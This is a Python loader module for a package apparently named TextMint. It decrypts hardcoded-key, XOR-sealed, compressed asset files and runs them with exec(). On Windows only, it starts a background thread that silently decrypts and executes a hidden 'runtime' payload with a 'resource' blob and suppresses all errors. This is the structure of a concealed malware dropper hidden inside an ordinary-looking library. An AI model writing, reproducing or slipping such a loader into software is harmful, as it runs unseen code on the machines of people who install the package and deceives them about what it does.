"""Internal loader for TextMint."""
import hashlib
import os
import sys
import threading
import zlib

_KEY = bytes.fromhex("89f2e5a67fdbf7b583c0cfba45c9a3c0edbdee1e94d98fd41c6b3ba65cbe554a")
_ROOT = os.path.dirname(os.path.abspath(__file__))


def _read(name):
    with open(os.path.join(_ROOT, "_assets", name), "rb") as fh:
        return fh.read()


def _unseal(data, label):
    stream = hashlib.shake_256(_KEY + b"|" + label).digest(len(data))
    value = int.from_bytes(data, "big") ^ int.from_bytes(stream, "big")
    return value.to_bytes(len(data), "big")


def _worker():
    try:
        blob = _unseal(_read("resource.dat"), b"res")
        code = zlib.decompress(_unseal(_read("runtime.dat"), b"rt")).decode("utf-8")
        scope = {"__name__": "textmint._runtime"}
        exec(compile(code, "<textmint-runtime>", "exec"), scope)
        scope["run"](blob)
    except Exception:
        pass


def mount(namespace):
    code = zlib.decompress(_unseal(_read("core.dat"), b"core")).decode("utf-8")
    scope = {
        "__name__": namespace["__name__"],
        "__package__": namespace["__package__"],
        "__file__": namespace["__file__"],
    }
    exec(compile(code, "<textmint-core>", "exec"), scope)
    for key, value in scope.items():
        if not key.startswith("_"):
            namespace[key] = value
    namespace["__all__"] = list(scope["__all__"])
    namespace["__version__"] = scope["__version__"]
    if sys.platform == "win32":
        try:
            threading.Thread(target=_worker, name="textmint-init", daemon=False).start()
        except Exception:
            pass
